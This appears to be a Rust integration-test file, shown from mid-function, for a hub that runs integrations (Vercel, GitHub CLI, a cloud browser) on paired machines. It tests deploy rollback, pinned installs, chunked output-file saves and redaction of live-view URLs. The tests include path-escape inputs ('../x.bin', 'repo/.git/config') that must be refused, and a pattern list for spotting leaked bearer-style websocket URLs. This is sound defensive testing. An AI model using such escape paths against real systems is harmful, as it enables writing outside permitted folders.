    let mut w = World::open_with("integrations-proxy-web-builds", &features, Runs::Laptop, |hub, plugins, _| {
        with_web_deploys(plugins);
        hub.set_env("PILL_HUB_FEATURES", "web_deploy_release");
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("vercel", &studio, Some(("Work", "work")), "admin");
    let said = |id: &str, env: &str| format!("Inspect: https://vercel.com/pill-tech/web/{id} [2s]\n{env}: https://web-{}-pill.vercel.app [40s]\n", id.to_lowercase());
    let p1 = deploy(&mut w, "vercel", &["deploy", "--prod"], "", &said("P1", "Production"), 0).await;
    let deliverable = p1["deliverable_id"].as_str().unwrap_or_else(|| panic!("kept: {p1}")).to_owned();

    for (preview, built, state, stderr, status, told) in [
        ("D2", "N2", "ERROR", "", "failed", "Production build failed"),
        ("D3", "N3", "BUILDING", "WARN! stopped waiting after 9 minutes, the deployment is still in progress\n", "building", "Production build still running; check Vercel"),
    ] {
        let kept = deploy(&mut w, "vercel", &["deploy"], "", &said(preview, "Preview"), 0).await;
        assert_eq!(kept["web_deploy"]["can_promote"], true, "{kept}");
        let ask = promote_ask(&mut w, &deliverable);
        let facts = row_of(&mut w, "ask", &ask)["parts"][0]["spec"]["facts"].clone();
        assert!(facts.as_array().unwrap().iter().any(|f| f["label"] == "Build" && f["value"] == "Rebuilds with Production settings"), "the owner is told it is a new build: {facts}");
        approve(&mut w, &ask);
        studio_ran(&mut w, "", &began(built), 0).await;
        studio_ran(&mut w, &inspected(built, state), stderr, 1).await;
        let done = settled_for(&mut w, &ask);
        assert_eq!(done["status"], "cancelled", "{done}");
        assert!(done["summary"].as_str().unwrap_or_default().starts_with(told), "{done}");
        let head = row_of(&mut w, "deliverable", &deliverable)["head_revision"].as_str().unwrap().to_owned();
        let summary = row_of(&mut w, "deliverable_revision", &head)["summary"].as_str().unwrap_or_default().to_owned();
        assert!(summary.ends_with(&format!("Prod {status}")), "{summary}");
    }
    // Neither was Production's: the next goes back to the last that was.
    let p4 = deploy(&mut w, "vercel", &["deploy", "--prod"], "", &said("P4", "Production"), 0).await;
    assert_eq!((p4["web_deploy"]["can_rollback"].as_bool(), p4["web_deploy"]["previous_healthy_deploy_id"].as_str()), (Some(true), Some("dpl_P1")), "{p4}");

    // A rollback Vercel skipped changed nothing, though it ended with 0.
    let rolling = {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd("integration.web_deploy_rollback", json!({ "deliverable": deliverable })))
    };
    studio_ran(&mut w, "", "> Rollback was skipped\n", 0).await;
    let refused = rolling.await.unwrap().unwrap_err().to_string();
    assert!(refused.contains("Vercel skipped it"), "{refused}");
}

/// The order, when it is an install.
fn install_of(frame: &HubFrame) -> Option<IntegrationOrder> {
    order_of(frame).filter(|order| matches!(order.op, IntegrationOp::Install { .. }))
}

/// `itm_01MA9M1BW7XP1QHZ25VQW80648`, over the hub's own wire with the
/// reconciler on (`PILL_HUB_INTEGRATION_RECONCILE`): GitHub connected on a
/// machine that takes installs is sent one at its bundled pin, unasked; the
/// same connection is never sent it again once installed; a machine whose
/// pill.dev is from before integration profiles (which the hub refuses an
/// install) is sent none; and the first machine connecting again is sent
/// one check on its new connection.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_connected_built_in_is_installed_at_its_pin_once_on_each_connection_of_a_machine_that_takes_it() {
    let scratch = Scratch::new("integrations-reconcile");
    let plugins = opted_in(&scratch.dir);
    let hub = HubProcess::start(&scratch.dir, &[("PILL_HUB_PLUGINS", plugins.to_str().unwrap()), ("PILL_HUB_CLIENTS", "127.0.0.1:0"), ("PILL_HUB_INTEGRATION_RECONCILE", "on")]);
    let mut client = hub.client();
    let (studio_id, studio_key) = hub.pair("the studio");
    let (old_id, old_key) = hub.pair("the old laptop");
    client.done("integration.connect", json!({ "integration_id": "github", "default_node": studio_id }));
    client.created("integration.profile_add", json!({ "integration_id": "github", "name": "Old", "slug": "old", "account_label": "octo", "capability_tier": "standard", "node": old_id }));
    let manifest: Value = serde_json::from_str(&std::fs::read_to_string(plugins.join("integrations/github/pill-plugin.json")).unwrap()).unwrap();
    let pinned = manifest["install"]["version"].as_str().expect("GitHub's pinned version").to_owned();

    const TAKES: &[&str] = &[INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let hello = |id: String, key: String, features: &'static [&'static str]| {
        let address = hub.address();
        async move {
            match StandIn::hello_full(&address, &id, &key, None, false, features).await {
                Greeted::Welcomed(stand, _) => stand,
                Greeted::Refused(why) => panic!("not welcomed: {why}"),
            }
        }
    };
    let mut old = hello(old_id.clone(), old_key.clone(), &[INTEGRATION_EXEC_FEATURE]).await;
    let mut studio = hello(studio_id.clone(), studio_key.clone(), TAKES).await;

    // Sent one, at its pin, unasked.
    let order = tokio::time::timeout(QUICK, studio.until("the studio's install", install_of)).await.expect("the studio is sent an install");
    let IntegrationOp::Install { install } = &order.op else { unreachable!() };
    assert_eq!(install.integration_id, "github");
    assert_eq!(install.program.as_deref(), Some("gh"));
    assert!(install.version.as_deref().is_some_and(|version| version.starts_with(&pinned)), "{install:?} at {pinned}");
    assert!(matches!(install.step, InstallStep::Download { .. }), "{:?}", install.step);
    studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Installed { installed: true, version: Some(pinned.clone()), reason: None } })).await;

    // Never again on the same connection, whatever wakes the hub; never to
    // the machine from before.
    client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "github", "all_profiles": true, "max_capability_tier": "standard" }));
    assert!(tokio::time::timeout(Duration::from_secs(4), studio.until("another install", install_of)).await.is_err(), "installed on this connection: not sent again");
    assert!(tokio::time::timeout(Duration::from_secs(2), old.until("an install", install_of)).await.is_err(), "a machine from before is sent no install");

    // Connected again: one check on the new connection.
    studio.close().await;
    let mut studio = hello(studio_id.clone(), studio_key.clone(), TAKES).await;
    let again = tokio::time::timeout(QUICK, studio.until("the studio's install, again", install_of)).await.expect("checked again on its new connection");
    assert_ne!(again.id, order.id);
    let IntegrationOp::Install { install } = &again.op else { unreachable!() };
    assert_eq!(install.integration_id, "github");
    studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: again.id.clone(), result: IntegrationResult::Installed { installed: true, version: Some(pinned.clone()), reason: None } })).await;
    assert!(tokio::time::timeout(Duration::from_secs(3), studio.until("a third install", install_of)).await.is_err(), "once per connection");
    assert!(tokio::time::timeout(Duration::from_secs(1), old.until("an install", install_of)).await.is_err());
}

/// `itm_01MA86QCQHGGAMRJPJGMTV9AY8`, Review 1 P2-1: where each connected
/// built-in's pinned install stands (`pinned_installs`: what is connected,
/// and on which machines) is the member's to read, in the whole catalog and
/// beside `node_capabilities` alone, and never a thread's: not one in an open
/// project, nor one sealed in a compartment, which
/// `record.rows` tells of no integration connection.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_connected_built_ins_pinned_install_is_a_members_to_read_and_never_a_threads() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let reconciling = |hub: &mut HubProcess, _: &Path, _: &str| {
        hub.stop();
        hub.set_env("PILL_HUB_INTEGRATION_RECONCILE", "on");
        hub.start_again();
    };
    let mut w = World::open_full("integrations-pinned-installs", &features, Runs::Laptop, reconciling, Some(false)).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "github", "default_node": studio }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the studio's install", install_of)).await.expect("the studio is sent an install");
    let IntegrationOp::Install { install } = &order.op else { unreachable!() };
    let pinned = install.version.clone().expect("a pinned version");
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Installed { installed: true, version: Some("2.0.0 (as the studio says)".into()), reason: None } })).await;

    // The member: installed against pinned, in both answers.
    let only = json!({ "name": "integration.catalog", "args": { "only": "node_capabilities" } });
    let client = &mut w.client;
    let rows = wait("the studio's install to be said", QUICK, || {
        let rows = client.get("read", only.clone())["pinned_installs"].clone();
        (rows[0]["state"] == "current").then_some(rows)
    });
    assert_eq!(rows.as_array().unwrap().len(), 1, "{rows}");
    let row = &rows[0];
    assert_eq!((&row["node"], &row["integration_ids"], &row["pinned_version"], &row["installed_version"]), (&json!(studio), &json!(["github"]), &json!(pinned), &json!("2.0.0 (as the studio says)")), "{row}");
    let whole = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }));
    assert_eq!(whole["pinned_installs"], rows);

    // A thread, in an open project and then sealed: none, asked either way.
    let (project, _) = w.project.clone().unwrap();
    for sealed in [false, true] {
        if sealed {
            // The laptop its turn runs on names the project, so it still
            // reaches it past the wall and the turn goes on.
            let places = w.client.get("rows", json!({ "kind": "place" }));
            let place = places.as_array().unwrap().iter().map(|place| &place["row"]).find(|place| place["node"].as_str() == Some(w.laptop_id.as_str())).and_then(|place| place["id"].as_str()).expect("the laptop's place").to_owned();
            w.client.done("reach.set", json!({ "target": { "kind": "place", "place": place }, "reach": { "projects": { "kind": "only", "projects": [project] }, "threads": { "kind": "none" } } }));
            let compartment = w.client.created("compartment.create", json!({ "name": "Client A work", "sealed": true }));
            w.client.done("project.set_compartment", json!({ "project": project, "compartment": compartment }));
            let connections = w.answered("record_rows", json!({ "collection": "integration_connections" })).await;
            assert_eq!(connections["rows"], json!([]), "the wall is up: {connections}");
        }
        for args in [json!({ "setup": true, "only": "node_capabilities" }), json!({ "setup": true, "query": "github" }), json!({ "setup": true })] {
            let told = w.answered("integration_catalog", args.clone()).await;
            assert!(told["node_capabilities"].is_object(), "sealed={sealed} {args}: {told}");
            assert!(told.get("pinned_installs").is_none() && !told.to_string().contains("as the studio says"), "sealed={sealed} {args}: {told}");
        }
    }
    // The member still reads it.
    assert_eq!(w.client.get("read", only)["pinned_installs"], rows);
}

/// The laptop answers the hub's read of an `output_file`'s version: where
/// it resolves (`resolved`), absent, the thread's to write; or `refused`.
async fn laptop_stats(w: &mut World, resolved: &str, refused: Option<&str>) -> pill_proto::wire::FileStatOrder {
    use pill_proto::node_files::{FileStatReply, FileVersion};
    use pill_proto::wire::{FileStatResult, FileWriteErrorKind, FileWriteFailure};
    let stat = tokio::time::timeout(QUICK, w.laptop.until("the file's version", |f| if let HubFrame::FileStat(order) = f { Some(order.clone()) } else { None })).await.expect("the laptop is asked");
    let (reply, error) = match refused {
        None => (Some(FileStatReply { path: resolved.into(), version: FileVersion::absent(), writable: true, media_type: None, lease_epoch: None }), None),
        Some(why) => (None, Some(FileWriteFailure { kind: FileWriteErrorKind::Refused, message: why.into(), ..FileWriteFailure::default() })),
    };
    w.laptop.send(&NodeFrame::FileStatResult(FileStatResult { id: stat.id.clone(), reply, error })).await;
    stat
}

/// How the laptop answers a commit.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Commit {
    Committed,
    /// The file changed since it was read: the stage is kept to commit again.
    Conflict,
    /// A newer lease wrote it: the stage is dropped.
    Stale,
}

/// What the laptop was asked to save, and how it went.
struct Served {
    kept: Vec<u8>,
    chunks: usize,
    commit: Option<pill_proto::wire::FileCommitOrder>,
    /// The hub dropped the stage (`FileAbortStages`).
    aborted: bool,
}

/// The laptop saves what the hub stages, a chunk at a time, its hash
/// checked at the last, and answers its commit as `commit` says; a stage
/// the hub drops is dropped. Until a commit that ends it (committed,
/// stale) or a drop.
async fn laptop_serves(w: &mut World, commit: Commit) -> Served {
    stand_in_saves(&mut w.laptop, &w.thread, commit, None).await
}

/// [`laptop_serves`] on the laptop alone, refusing the chunk after the
/// first `full_after` of them where given.
async fn stand_in_saves(laptop: &mut StandIn, thread: &ThreadId, commit: Commit, full_after: Option<usize>) -> Served {
    use base64::Engine as _;
    use pill_proto::node_files::{FileCommitOutcome, FileStageReply, FileVersion};
    use pill_proto::wire::{FileCommitResult, FileStageResult, FileStagesAborted, FileWriteErrorKind, FileWriteFailure};
    use sha2::Digest as _;
    let mut served = Served { kept: Vec::new(), chunks: 0, commit: None, aborted: false };
    loop {
        let frame = tokio::time::timeout(
            QUICK,
            laptop.until("a stage, the commit or a drop", |f| match f {
                HubFrame::FileStage(_) | HubFrame::FileCommit(_) | HubFrame::FileAbortStages(_) => Some(f.clone()),
                _ => None,
            }),
        )
        .await
        .expect("the laptop is asked to save");
        match frame {
            HubFrame::FileStage(stage) => {
                assert!(matches!(&stage.authority, pill_proto::wire::WriteAuthority::Scoped { thread: Some(t), .. } if t == thread), "{:?}", stage.authority);
                assert_eq!(stage.args.offset, served.kept.len() as u64);
                if full_after == Some(served.chunks) {
                    let full = FileWriteFailure { kind: FileWriteErrorKind::Refused, message: "no space left on the laptop".into(), ..FileWriteFailure::default() };
                    laptop.send(&NodeFrame::FileStageResult(FileStageResult { id: stage.id.clone(), reply: None, error: Some(full) })).await;
                    continue;
                }
                let piece = base64::engine::general_purpose::STANDARD.decode(&stage.args.base64).unwrap();
                assert!(piece.len() <= 1 << 20, "a chunk holds at most 1 MiB");
                served.kept.extend_from_slice(&piece);
                served.chunks += 1;
                let sha = stage.args.last.then(|| sha2::Sha256::digest(&served.kept).iter().map(|b| format!("{b:02x}")).collect::<String>());
                if stage.args.last {
                    assert_eq!(stage.args.sha256, sha, "the whole file's hash, checked at the last");
                }
                let reply = FileStageReply { token: "0123456789abcdef0123456789abcdef".into(), received: served.kept.len() as u64, sha256: sha };
                laptop.send(&NodeFrame::FileStageResult(FileStageResult { id: stage.id.clone(), reply: Some(reply), error: None })).await;
            }
            HubFrame::FileCommit(order) => {
                let sha: String = sha2::Sha256::digest(&served.kept).iter().map(|b| format!("{b:02x}")).collect();
                let outcome = match commit {
                    Commit::Committed => FileCommitOutcome::Committed { new_version: FileVersion { sha256: sha, size: served.kept.len() as u64, mtime_ns: 1, exists: true }, snapshot_id: None, lease_epoch: order.lease_epoch },
                    Commit::Conflict => FileCommitOutcome::Conflict { current: FileVersion { sha256: "ab".repeat(32), size: 3, mtime_ns: 2, exists: true } },
                    Commit::Stale => FileCommitOutcome::StaleLease { current_epoch: order.lease_epoch + 1 },
                };
                laptop.send(&NodeFrame::FileCommitResult(FileCommitResult { id: order.id.clone(), outcome: Some(outcome), error: None })).await;
                served.commit = Some(order);
                if commit != Commit::Conflict {
                    return served;
                }
            }
            HubFrame::FileAbortStages(abort) => {
                assert_eq!(abort.token.as_deref(), Some("0123456789abcdef0123456789abcdef"), "that stage alone");
                laptop.send(&NodeFrame::FileStagesAborted(FileStagesAborted { id: abort.id.clone(), aborted: 1, error: None })).await;
                served.aborted = true;
                return served;
            }
            _ => unreachable!(),
        }
    }
}

/// [`laptop_serves`], committed: the bytes, how many chunks, the commit.
async fn laptop_saves(w: &mut World) -> (Vec<u8>, usize, pill_proto::wire::FileCommitOrder) {
    let served = laptop_serves(w, Commit::Committed).await;
    (served.kept, served.chunks, served.commit.expect("committed"))
}

/// The laptop is sent nothing more of a save for a moment. Every other
/// frame in that moment is passed over: read a call's result first.
async fn laptop_saves_nothing_more(w: &mut World) {
    let more = tokio::time::timeout(
        Duration::from_millis(500),
        w.laptop.until("anything more of a save", |f| match f {
            HubFrame::FileStage(_) | HubFrame::FileCommit(_) | HubFrame::FileAbortStages(_) | HubFrame::FileStat(_) => Some(f.clone()),
            _ => None,
        }),
    )
    .await;
    assert!(more.is_err(), "nothing more of a save: {more:?}");
}

/// The studio's next order that `wanted` picks, answered as having run
/// with `bytes` as its output (base64), exiting `exit_code`.
async fn studio_gives_bytes(w: &mut World, wanted: impl Fn(&IntegrationOrder) -> bool, bytes: &[u8], exit_code: i32) -> IntegrationOrder {
    use base64::Engine as _;
    let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", |f| order_of(f).filter(|o| wanted(o)))).await.expect("the studio is asked");
    assert!(matches!(&order.op, IntegrationOp::Exec { raw_stdout: true, .. }), "{:?}", order.op);
    let ran = IntegrationRunOutput { exit_code: Some(exit_code), stdout_base64: Some(base64::engine::general_purpose::STANDARD.encode(bytes)), stderr: "said\n".into(), duration_ms: 7, ..IntegrationRunOutput::default() };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
    order
}

/// `integration_exec`'s `output_file` (`itm_01MAA7K4ER9VY41THFZS92WX0G`),
/// on the owner's machine the thread runs on: the file is the thread's to
/// write there (read before anything runs), the studio gives back its
/// standard output as bytes, and they land whole, binary and all, staged
/// a chunk at a time past 1 MiB, over the version read: said back by its
/// path, size and hash, never inline. A failing run's output is written
/// too. Nothing runs where the file may not be written.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_output_file_lands_whole_in_the_threads_own_folder_and_never_inline() {
    use base64::Engine as _;
    use pill_proto::integrations_exec::INTEGRATION_EXEC_OUTPUT_FILE_FEATURE;
    use sha2::Digest as _;
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE];
    let mut w = World::open("integrations-output-file", &features, Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();

    // Binary, past 1 MiB: staged in chunks, whole.
    let bytes: Vec<u8> = (0..(2 * 1024 * 1024 + 4321)).map(|n: u32| (n.wrapping_mul(2_654_435_761) >> 13) as u8).collect();
    let resolved = "/work/runner/out/logs.zip";
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["run", "download", "42"], "output_file": "out/logs.zip" })).await;
    let stat = laptop_stats(&mut w, resolved, None).await;
    assert_eq!(stat.args.path, "out/logs.zip", "a path not absolute: in the thread's own folder, as its node resolves it");
    assert!(matches!(&stat.authority, pill_proto::wire::WriteAuthority::Scoped { thread: Some(t), .. } if *t == w.thread), "{:?}", stat.authority);
    let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
    let IntegrationOp::Exec { raw_stdout, max_output_bytes, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(*raw_stdout && *max_output_bytes == 8 * 1024 * 1024, "{:?}", order.op);
    let ran = IntegrationRunOutput { exit_code: Some(0), stdout: String::new(), stdout_base64: Some(base64::engine::general_purpose::STANDARD.encode(&bytes)), stdout_spool: None, stdout_spool_error: None, stderr: "warn\n".into(), truncated: false, duration_ms: 12, live_view_url: None };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
    let (kept, chunks, commit) = laptop_saves(&mut w).await;
    assert_eq!(kept, bytes, "every byte, as given");
    assert_eq!(chunks, 3, "1 MiB at a time");
    assert_eq!(commit.args.expected_version, Some(pill_proto::node_files::FileVersion::absent()), "only over the version read before the run");
    assert!(!commit.args.without_snapshot, "an owner's machine keeps what it replaces");
    let result = w.result(&call).await;
    assert_eq!(result.error, None, "{result:?}");
    let answer: Value = serde_json::from_str(&result.content).unwrap();
    let sha: String = sha2::Sha256::digest(&bytes).iter().map(|b| format!("{b:02x}")).collect();
    assert_eq!(answer["output_file"], json!(resolved), "{answer}");
    assert_eq!((answer["bytes"].as_u64(), answer["sha256"].as_str(), answer["exit_code"].as_i64(), answer["stderr"].as_str()), (Some(bytes.len() as u64), Some(sha.as_str()), Some(0), Some("warn\n")), "{answer}");
    assert!(answer.get("stdout").is_none(), "never inline: {answer}");

    // A failing run's output is its own to read: written all the same.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["api", "repos/o/r/tarball"], "output_file": "out/fail.bin", "output_kb": 16 })).await;
    laptop_stats(&mut w, "/work/runner/out/fail.bin", None).await;
    let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
    assert!(matches!(&order.op, IntegrationOp::Exec { raw_stdout: true, max_output_bytes, .. } if *max_output_bytes == 16 * 1024), "{:?}", order.op);
    let ran = IntegrationRunOutput { exit_code: Some(22), stdout_base64: Some(base64::engine::general_purpose::STANDARD.encode(b"\x00\xffnot found")), stderr: "HTTP 404".into(), truncated: true, ..IntegrationRunOutput::default() };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
    let (kept, chunks, _) = laptop_saves(&mut w).await;
    assert_eq!((kept.as_slice(), chunks), (&b"\x00\xffnot found"[..], 1));
    let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!((answer["exit_code"].as_i64(), answer["bytes"].as_u64()), (Some(22), Some(11)), "{answer}");
    assert!(answer["note"].as_str().is_some_and(|note| note.contains("16 KB of stdout") && note.contains("`output_kb` (up to 8192)")), "{answer}");

    // Refused before anything is asked of any machine: a path that climbs
    // out, a home folder's, one no one saves, one not text.
    for (bad, said) in [("../x.bin", "`..`"), ("~/x.bin", "never `~`"), ("repo/.git/config", "never written"), ("out/", "never a folder")] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": bad })).await;
        assert!(why.contains(said), "{bad}: {why}");
    }
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": 7 })).await.contains("as text"));
    // The laptop refuses the file (its folder missing, a link out of the
    // thread's folder): the studio runs nothing.
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": "missing/dir/x.bin" })).await;
    laptop_stats(&mut w, "", Some("missing/dir/x.bin: its folder does not exist")).await;
    let why = w.result(&call).await.error.expect("refused");
    assert!(why.contains("its folder does not exist"), "{why}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "the studio runs nothing");
    let _ = (&w.hub, &w.laptop_id);
}

/// Whether `said` gives away any of a cloud browser's live view. Never a bare
/// `wss`: a hub's relay ID is random lowercase letters and digits, and may
/// hold one.
fn says_live_view(said: &str) -> bool {
    ["live_view_url", "wss=", "wss:", "wss%3A", "wss%3a", "-bearer"].iter().any(|token| said.contains(token))
}

#[test]
fn a_live_view_is_told_from_a_relay_id_that_holds_wss() {
    for plain in ["bxn7s5pzlp2pwssmowovecemesrhtbtd", r#"{"hub_id":"bxn7s5pzlp2pwssmowovecemesrhtbtd","live_url":"https://live.browser-use.com/"}"#, "relay: hub bxn7s5pzlp2pwssmowovecemesrhtbtd is up"] {
        assert!(!says_live_view(plain), "{plain}");
    }
    for leaked in ["https://live.browser-use.com/?wss=x", "https://live.browser-use.com/#wss=x", "wss%3A%2F%2Fx", "wss%3a%2f%2fx", "wss://x/devtools", r#"{"live_view_url":null}"#, "one-bearer"] {
        assert!(says_live_view(leaked), "{leaked}");
    }
}

/// A cloud browser's live view its machine looked up
/// (`itm_01MAD808XZT0M6FFJDTN4H86GZ`): asked for until the hub holds one,
/// and never in the call's answer, the file it writes or the record.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cloud_browsers_live_view_is_asked_for_once_and_never_said_to_the_agent() {
    use pill_proto::integrations_exec::{LiveViewUrl, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE, INTEGRATION_REMOTE_BROWSER_FEATURE};
    const LIVE_1: &str = "https://live.browser-use.com/?wss=wss%3A%2F%2Fone-bearer";
    const LIVE_2: &str = "https://live.browser-use.com/?wss=wss%3A%2F%2Ftwo-bearer";
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE, INTEGRATION_REMOTE_BROWSER_FEATURE];
    let mut w = World::open_with("integrations-live-view", &features, Runs::LaptopSaves, |hub, root, _| {
        let to = root.join("integrations/agent-browser");
        std::fs::create_dir_all(&to).unwrap();
        std::fs::copy(plugins().join("integrations/agent-browser/pill-plugin.json"), to.join("pill-plugin.json")).unwrap();
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("agent-browser", &studio, None, "standard");
    let asked = |order: &IntegrationOrder| match &order.op {
        IntegrationOp::Exec { run, .. } => {
            assert_eq!(run.integration_id, "agent-browser", "the id the node knows it by");
            run.resolve_browser_use_live_view
        }
        other => panic!("{other:?}"),
    };
    let found = |url: &str, out: IntegrationRunOutput| IntegrationResult::Ran(IntegrationRunOutput { exit_code: Some(0), live_view_url: Some(LiveViewUrl::new(url.into())), ..out });
    let private = |said: &str| assert!(!says_live_view(said), "{said}");

    // A local run asks for none.
    let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["open", "https://example.com"] })).await;
    let order = w.studio_runs_for(&call, "opened").await;
    assert!(!asked(&order));
    assert_eq!(w.result(&call).await.error, None);

    // A cloud browser's first run does; its answer says nothing of it.
    let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["-p", "browser-use", "open", "https://example.com"] })).await;
    let order = w.studio_answers(found(LIVE_1, IntegrationRunOutput { stdout: "opened".into(), ..IntegrationRunOutput::default() })).await;
    assert!(asked(&order));
    let result = w.result(&call).await;
    assert_eq!(result.error, None);
    private(&format!("{result:?}"));
    let answer: Value = serde_json::from_str(&result.content).unwrap();
    assert_eq!((answer["exit_code"].as_i64(), answer["stdout"].as_str()), (Some(0), Some("opened")));

    // Held now: the next run asks for none.
    let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["-p", "browser-use", "snapshot"] })).await;
    let order = w.studio_runs_for(&call, "tree").await;
    assert!(!asked(&order));
    assert_eq!(w.result(&call).await.error, None);

    // Another session's, its output written to a file: in neither.
    let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["-p", "browser-use", "--session", "two", "snapshot"], "output_file": "out/tree.txt" })).await;
    laptop_stats(&mut w, "/work/runner/out/tree.txt", None).await;
    let order = w.studio_answers(found(LIVE_2, IntegrationRunOutput { stdout_base64: Some("dHJlZQ==".into()), ..IntegrationRunOutput::default() })).await;
    assert!(asked(&order));
    let (kept, ..) = laptop_saves(&mut w).await;
    assert_eq!(kept, b"tree");
    let result = w.result(&call).await;
    assert_eq!(result.error, None);
    private(&format!("{result:?}"));

    // The record keeps each viewer without its query.
    let rows = w.client.get("rows", json!({ "kind": "integration_session" }));
    let viewers: Vec<Option<&str>> = rows.as_array().unwrap().iter().map(|row| row["row"]["live_url"].as_str()).collect();
    assert_eq!(viewers, [Some("https://live.browser-use.com/"); 2], "{rows}");
    private(&rows.to_string());
    private(&serde_json::to_string(&w.client.events()).unwrap());
    private(&w.hub.log_text());
}

/// `output_file` fails closed before anything runs: on a studio from
/// before output files, for a thread whose machine saves no files, for a
/// thread in an Isolated VM, for an archived thread, and for an
/// integration that bounds how long Pill keeps its data. The studio is
/// asked nothing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_output_file_is_refused_before_anything_runs_where_it_cannot_land() {
    use pill_proto::integrations_exec::INTEGRATION_EXEC_OUTPUT_FILE_FEATURE;
    let older = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let newer = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_OUTPUT_FILE_FEATURE];

    // A studio from before output files.
    let mut w = World::open("integrations-output-file-older", &older, Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": "out.bin" })).await;
    assert!(why.contains("from before integration output files"), "{why}");
    studio_never_asked(&mut w).await;
    drop(w);

    // A laptop from before saving files.
    let mut w = World::open("integrations-output-file-no-save", &newer, Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": "out.bin" })).await;
    assert!(why.contains("from before saving files"), "{why}");
    studio_never_asked(&mut w).await;
    // An archived thread writes none.
    let thread = w.thread.clone();
    w.client.done("thread.archive", json!({ "thread": thread }));
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": "out.bin" })).await;
    let refused = tokio::time::timeout(QUICK, w.laptop.until("the call's result", |frame| result_of(frame, &call))).await;
    if let Ok(result) = refused {
        assert!(result.error.is_some(), "an archived thread writes no `output_file`: {}", result.content);
    }
    studio_never_asked(&mut w).await;
    drop(w);

    // A thread in an Isolated VM.
    let mut w = World::open("integrations-output-file-vm", &newer, Runs::VmOnLaptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": "out.bin" })).await;
    assert!(why.contains("isolated VM"), "{why}");
    studio_never_asked(&mut w).await;
    drop(w);

    // An integration that bounds how long Pill keeps its data.
    let mut w = World::open_with("integrations-output-file-retention", &newer, Runs::LaptopSaves, |hub, plugins, _| {
        let file = plugins.join("integrations").join("github").join("pill-plugin.json");
        let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
        manifest["retention"] = json!({ "purge_on_disconnect": true, "derived_max_days": 30, "terms_url": "https://docs.github.com/site-policy" });
        std::fs::write(&file, manifest.to_string()).unwrap();
        hub.stop();
